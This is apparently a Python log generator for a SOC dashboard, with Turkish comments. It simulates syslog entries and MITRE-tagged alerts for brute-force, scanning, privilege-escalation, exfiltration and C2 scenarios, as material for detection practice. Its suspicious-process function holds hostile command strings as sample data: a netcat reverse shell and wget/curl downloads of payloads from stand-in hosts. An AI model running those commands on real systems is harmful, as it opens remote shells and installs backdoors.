"""
SOC Dashboard - Log Üreteci
Gerçekçi güvenlik logları simüle eder (syslog formatı)
"""

import random
import time
import json
import os
from datetime import datetime, timedelta

LOG_FILE = "data/logs/security.log"
ALERT_FILE = "data/alerts.json"

INTERNAL_IPS = [
    "192.168.1.10", "192.168.1.15", "192.168.1.20",
    "192.168.1.25", "192.168.1.30", "10.0.0.5"
]

EXTERNAL_IPS = [
    "45.33.32.156", "198.51.100.23", "203.0.113.42",
    "185.220.101.5", "91.108.4.1", "104.21.44.12"
]

USERS = ["admin", "root", "dilruba", "guest", "service_acc", "deploy_user"]
SERVICES = ["sshd", "sudo", "apache2", "nginx", "kernel", "systemd", "auditd"]

SCAN_PORTS = [22, 23, 80, 443, 3306, 5432, 8080, 8443, 3389, 6379, 27017]


def timestamp(offset_seconds=0):
    t = datetime.now() - timedelta(seconds=offset_seconds)
    return t.strftime("%b %d %H:%M:%S")


def make_log(ts, host, service, message):
    return f"{ts} {host} {service}: {message}"


# --- Saldırı Senaryoları ---

def brute_force_logs(count=15):
    """SSH brute-force: kısa sürede çok sayıda başarısız giriş"""
    logs = []
    src = random.choice(EXTERNAL_IPS)
    target_user = random.choice(["root", "admin", "ubuntu"])
    for i in range(count):
        ts = timestamp(count - i)
        logs.append(make_log(ts, "server01", "sshd",
            f"Failed password for {target_user} from {src} port {random.randint(40000,65000)} ssh2"))
    # Son girişi başarılı yap (ihlal simülasyonu)
    if random.random() < 0.3:
        logs.append(make_log(timestamp(), "server01", "sshd",
            f"Accepted password for {target_user} from {src} port {random.randint(40000,65000)} ssh2"))
    return logs, src, target_user


def port_scan_logs():
    """Port tarama: farklı portlara bağlantı denemeleri"""
    logs = []
    src = random.choice(EXTERNAL_IPS)
    ports = random.sample(SCAN_PORTS, k=random.randint(6, 10))
    for i, port in enumerate(ports):
        ts = timestamp(len(ports) - i)
        logs.append(make_log(ts, "firewall01", "kernel",
            f"[UFW BLOCK] IN=eth0 SRC={src} DST=192.168.1.1 PROTO=TCP DPT={port} SYN"))
    return logs, src


def privilege_escalation_logs():
    """Beklenmedik sudo / root erişimi"""
    logs = []
    user = random.choice(["guest", "service_acc", "deploy_user"])
    src = random.choice(INTERNAL_IPS)
    ts = timestamp()
    logs.append(make_log(ts, "server01", "sudo",
        f"{user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND=/bin/bash"))
    logs.append(make_log(timestamp(1), "server01", "sshd",
        f"session opened for user root by {user}(uid=0)"))
    return logs, user, src


def data_exfiltration_logs():
    """Büyük veri transferi"""
    logs = []
    src = random.choice(INTERNAL_IPS)
    dst = random.choice(EXTERNAL_IPS)
    size_mb = random.randint(500, 2000)
    ts = timestamp()
    logs.append(make_log(ts, "firewall01", "kernel",
        f"[UFW ALLOW] OUT=eth0 SRC={src} DST={dst} PROTO=TCP DPT=443 LEN={size_mb * 1024}"))
    logs.append(make_log(timestamp(1), "server01", "auditd",
        f"type=SYSCALL msg=audit: syscall=sendfile success=yes bytes={size_mb * 1024 * 1024} key=data_transfer"))
    return logs, src, dst, size_mb


def c2_beacon_logs():
    """C2 beacon: düzenli aralıklı dış bağlantı"""
    logs = []
    src = random.choice(INTERNAL_IPS)
    dst = random.choice(EXTERNAL_IPS)
    for i in range(5):
        ts = timestamp(i * 60)
        logs.append(make_log(ts, "server01", "kernel",
            f"[UFW ALLOW] OUT=eth0 SRC={src} DST={dst} PROTO=TCP DPT=4444 LEN=64"))
    return logs, src, dst


def suspicious_process_logs():
    """Şüpheli process çalıştırma"""
    logs = []
    suspicious = random.choice([
        "nc -e /bin/bash", "python3 -c import socket",
        "wget http://malware.example/payload.sh",
        "curl -o /tmp/backdoor http://evil.example/shell"
    ])
    user = random.choice(USERS)
    ts = timestamp()
    logs.append(make_log(ts, "server01", "auditd",
        f"type=EXECVE msg=audit: argc=3 a0=\"{suspicious.split()[0]}\" a1=\"{suspicious}\" uid={random.randint(1000,1099)}"))
    return logs, user, suspicious


def normal_logs(count=5):
    """Normal sistem logları (gürültü)"""
    logs = []
    for _ in range(count):
        ts = timestamp(random.randint(0, 300))
        service = random.choice(SERVICES)
        msg = random.choice([
            "session opened for user dilruba",
            "Accepted publickey for dilruba from 192.168.1.5",
            "systemd: Started Daily apt download activities",
            "kernel: EXT4-fs (sda1): re-mounted",
            "sudo: dilruba : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/apt update"
        ])
        logs.append(make_log(ts, "server01", service, msg))
    return logs


# --- Alert Üreteci ---

def create_alert(alert_type, severity, source_ip, details, mitre_id, mitre_name):
    return {
        "id": f"ALT-{int(time.time())}-{random.randint(100,999)}",
        "timestamp": datetime.now().isoformat(),
        "type": alert_type,
        "severity": severity,
        "source_ip": source_ip,
        "details": details,
        "mitre_id": mitre_id,
        "mitre_technique": mitre_name,
        "status": "open"
    }


def load_alerts():
    if os.path.exists(ALERT_FILE):
        with open(ALERT_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    return []


def save_alerts(alerts):
    os.makedirs("data", exist_ok=True)
    with open(ALERT_FILE, "w", encoding="utf-8") as f:
        json.dump(alerts, f, ensure_ascii=False, indent=2)


def generate_scenario():
    """Rastgele bir saldırı senaryosu seç ve logla"""
    os.makedirs("data/logs", exist_ok=True)
    alerts = load_alerts()
    new_logs = []
    new_alert = None

    scenario = random.choices(
        ["brute_force", "port_scan", "privesc", "exfil", "c2", "suspicious_proc", "normal"],
        weights=[20, 15, 10, 10, 10, 10, 25]
    )[0]

    if scenario == "brute_force":
        logs, src, user = brute_force_logs()
        new_logs = logs
        new_alert = create_alert(
            "Brute Force", "HIGH", src,
            f"{len(logs)} başarısız SSH girişi — hedef kullanıcı: {user}",
            "T1110", "Brute Force"
        )

    elif scenario == "port_scan":
        logs, src = port_scan_logs()
        new_logs = logs
        new_alert = create_alert(
            "Port Scan", "MEDIUM", src,
            f"{len(logs)} farklı porta bağlantı denemesi tespit edildi",
            "T1046", "Network Service Discovery"
        )

    elif scenario == "privesc":
        logs, user, src = privilege_escalation_logs()
        new_logs = logs
        new_alert = create_alert(
            "Privilege Escalation", "CRITICAL", src,
            f"Yetkisiz root erişimi — kullanıcı: {user}",
            "T1078", "Valid Accounts"
        )

    elif scenario == "exfil":
        logs, src, dst, size = data_exfiltration_logs()
        new_logs = logs
        new_alert = create_alert(
            "Data Exfiltration", "CRITICAL", src,
            f"{size} MB veri dışarıya aktarıldı → {dst}",
            "T1041", "Exfiltration Over C2 Channel"
        )

    elif scenario == "c2":
        logs, src, dst = c2_beacon_logs()
        new_logs = logs
        new_alert = create_alert(
            "C2 Beacon", "HIGH", src,
            f"Düzenli aralıklı C2 iletişimi tespit edildi → {dst}:4444",
            "T1071", "Application Layer Protocol"
        )

    elif scenario == "suspicious_proc":
        logs, user, cmd = suspicious_process_logs()
        new_logs = logs
        new_alert = create_alert(
            "Suspicious Process", "HIGH", "192.168.1.10",
            f"Şüpheli komut çalıştırıldı: {cmd[:50]}",
            "T1059", "Command and Scripting Interpreter"
        )

    else:
        new_logs = normal_logs()

    # Logları dosyaya yaz
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        for log in new_logs:
            f.write(log + "\n")

    # Alert varsa kaydet
    if new_alert:
        alerts.append(new_alert)
        # Son 200 alert'i tut
        alerts = alerts[-200:]
        save_alerts(alerts)
        print(f"[{new_alert['severity']}] {new_alert['type']} — {new_alert['source_ip']}")
        return new_alert

    return None


def generate_initial_dataset(count=50):
    """Başlangıç için toplu log ve alert üret"""
    print(f"{count} senaryo üretiliyor...")
    for i in range(count):
        generate_scenario()
        time.sleep(0.05)
    print("Tamamlandı.")


if __name__ == "__main__":
    import sys
    if len(sys.argv) > 1 and sys.argv[1] == "--init":
        generate_initial_dataset(60)
    else:
        # Sürekli mod: her 3 saniyede bir senaryo
        print("Log üreteci çalışıyor (Ctrl+C ile dur)...")
        while True:
            generate_scenario()
            time.sleep(3)
